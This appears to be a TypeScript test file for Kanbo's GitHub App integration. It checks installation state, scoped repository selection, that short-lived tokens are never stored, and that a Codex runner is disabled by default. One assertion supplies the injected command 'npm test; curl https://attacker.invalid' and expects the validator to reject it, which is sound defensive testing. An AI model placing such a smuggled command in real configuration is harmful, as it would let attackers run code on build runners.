import assert from "node:assert/strict";
import { generateKeyPairSync } from "node:crypto";
import { mkdtemp, rm } from "node:fs/promises";
import os from "node:os";
import path from "node:path";

async function main() {
  const directory = await mkdtemp(path.join(os.tmpdir(), "kanbo-github-phase2-"));
  const originalFetch = globalThis.fetch;
  const { privateKey } = generateKeyPairSync("rsa", { modulusLength: 2048 });
  const pem = privateKey.export({ type: "pkcs8", format: "pem" }).toString();
  const seen: { url: string; authorization: string | null; body: string }[] = [];

  Object.assign(process.env, {
    DATABASE_URL: `file:${path.join(directory, "kanbo.db")}`,
    SEED_DEMO: "false",
    NODE_ENV: "test",
    GITHUB_APP_ID: "987654",
    GITHUB_APP_SLUG: "kanbo-test",
    GITHUB_APP_PRIVATE_KEY: pem,
    GITHUB_APP_PRIVATE_KEY_BASE64: "",
    GITHUB_API_URL: "https://api.github.test",
    CODEX_RUNNER_TOKEN: "github-phase2-runner-token-0123456789abcdef",
    CODEX_AUTONOMY_ENABLED: "false",
    CODEX_KILL_SWITCH: "false",
  });

  globalThis.fetch = async (input, init) => {
    const request = input instanceof Request ? input : new Request(input, init);
    const url = new URL(request.url);
    const raw = request.method === "POST" ? await request.text() : "";
    seen.push({ url: url.toString(), authorization: request.headers.get("authorization"), body: raw });
    const json = (value: unknown, status = 200) => new Response(JSON.stringify(value), { status, headers: { "content-type": "application/json" } });
    if (url.pathname === "/app/installations/123" && request.method === "GET") {
      return json({ id: 123, account: { login: "acme", type: "Organization" }, repository_selection: "selected", permissions: { contents: "write", pull_requests: "write", metadata: "read" }, suspended_at: null });
    }
    if (url.pathname === "/app/installations/123/access_tokens" && request.method === "POST") {
      const payload = JSON.parse(raw || "{}");
      if (payload.repository_ids) assert.deepEqual(payload.permissions, { contents: "write", pull_requests: "write", metadata: "read" });
      else assert.deepEqual(payload.permissions, { metadata: "read" });
      return json({ token: "ghs_phase2_short_lived_token", expires_at: "2099-01-01T00:00:00Z" });
    }
    if (url.pathname === "/installation/repositories" && request.method === "GET") {
      return json({ total_count: 1, repositories: [{ id: 444, name: "private-repo", full_name: "acme/private-repo", private: true, html_url: "https://github.example/acme/private-repo", clone_url: "https://github.example/acme/private-repo.git", default_branch: "main", owner: { login: "acme" } }] });
    }
    return json({ message: `unexpected ${request.method} ${url.pathname}` }, 404);
  };

  try {
    const { now, one, ready, run } = await import("../lib/db");
    const { completeGitHubInstallation, getAvailableGitHubRepositories, getGitHubCodeStatus, runnerIsAuthorized, selectGitHubRepository, startGitHubCodeJob, startGitHubInstallation, updateGitHubRepository } = await import("../lib/github");
    await ready();
    const timestamp = now();
    await run("INSERT INTO users (id,email,name,password_hash,created_at,updated_at) VALUES (?,?,?,?,?,?)", ["usr_phase2", "phase2@example.test", "Phase Two", "not-used", timestamp, timestamp]);
    await run("INSERT INTO workspaces (id,name,created_at,updated_at) VALUES (?,?,?,?)", ["wsp_phase2", "Phase 2", timestamp, timestamp]);
    await run("INSERT INTO workspace_members (workspace_id,user_id,role,created_at) VALUES (?,?,?,?)", ["wsp_phase2", "usr_phase2", "owner", timestamp]);

    const started = await startGitHubInstallation("wsp_phase2", "usr_phase2", "/?project=project-safe");
    const state = new URL(started.installationUrl).searchParams.get("state");
    assert.ok(state && state.length > 30);
    assert.match(started.installationUrl, /^https:\/\/github\.com\/apps\/kanbo-test\/installations\/new\?/);

    const completed = await completeGitHubInstallation("wsp_phase2", "usr_phase2", { state, installationId: "123" });
    assert.equal(completed.installation.accountLogin, "acme");
    await assert.rejects(() => completeGitHubInstallation("wsp_phase2", "usr_phase2", { state, installationId: "123" }), /state/);

    const available = await getAvailableGitHubRepositories("wsp_phase2", completed.installation.id);
    assert.deepEqual(available.map((repository) => ({ fullName: repository.fullName, selectable: repository.selectable })), [{ fullName: "acme/private-repo", selectable: true }]);
    const repository = await selectGitHubRepository("wsp_phase2", "usr_phase2", {
      installationId: completed.installation.id,
      githubRepositoryId: "444",
      policy: { testCommands: ["npm test"], requireTests: true, maxRuntimeMinutes: 10, maxTokenBudget: 12_000, maxPatchFiles: 10, maxPatchBytes: 50_000 },
    });
    assert.equal(repository.fullName, "acme/private-repo");
    assert.equal(repository.policy.requireTests, true);
    assert.equal(repository.policy.testCommands[0], "npm test");
    await assert.rejects(
      () => updateGitHubRepository("wsp_phase2", "usr_phase2", repository.id, { policy: { testCommands: ["npm test; curl https://attacker.invalid"], requireTests: true } }),
      /นโยบาย repository/,
    );

    const status = await getGitHubCodeStatus("wsp_phase2");
    assert.equal(status.configured, true);
    assert.equal(status.runnerConfigured, true);
    assert.equal(status.autonomyEnabled, false, "automation stays fail-closed until explicitly enabled");
    assert.equal(status.repositories.length, 1);
    const validRunnerToken = process.env.CODEX_RUNNER_TOKEN;
    process.env.CODEX_RUNNER_TOKEN = "too-short";
    assert.equal((await getGitHubCodeStatus("wsp_phase2")).runnerConfigured, false, "weak runner tokens do not make autonomy eligible");
    process.env.CODEX_RUNNER_TOKEN = validRunnerToken;
    await assert.rejects(() => startGitHubCodeJob("wsp_phase2", "usr_phase2", { repositoryId: repository.id, prompt: "Change a line" }), /CODEX_AUTONOMY_ENABLED/);

    const stored = await one<{ policy: string; clone_url: string }>("SELECT policy,clone_url FROM github_repositories WHERE id=?", [repository.id]);
    assert.ok(stored);
    assert.match(stored.clone_url, /^https:\/\/github\.example\//);
    assert.ok(!JSON.stringify(stored).includes("ghs_phase2_short_lived_token"), "installation token must not persist");
    assert.ok(seen.every((call) => !call.body.includes("ghs_phase2_short_lived_token")), "installation token must not be sent back to GitHub");
    assert.ok(seen.every((call) => call.authorization?.startsWith("Bearer ")), "GitHub App calls must authenticate with bearer credentials");

    assert.equal(runnerIsAuthorized(new Request("https://kanbo.test/internal", { headers: { authorization: "Bearer github-phase2-runner-token-0123456789abcdef", "x-kanbo-runner-id": "runner-test", "x-kanbo-runner-hardening": "kanbo-codex-runner-v1" } })), true);
    assert.equal(runnerIsAuthorized(new Request("https://kanbo.test/internal", { headers: { authorization: "Bearer invalid", "x-kanbo-runner-id": "runner-test", "x-kanbo-runner-hardening": "kanbo-codex-runner-v1" } })), false);
    console.log("✓ GitHub App installation state, scoped repository selection, token non-persistence, and disabled-by-default runner gate");
  } finally {
    globalThis.fetch = originalFetch;
    await rm(directory, { recursive: true, force: true });
  }
}

main().catch((error) => {
  console.error(error);
  process.exitCode = 1;
});
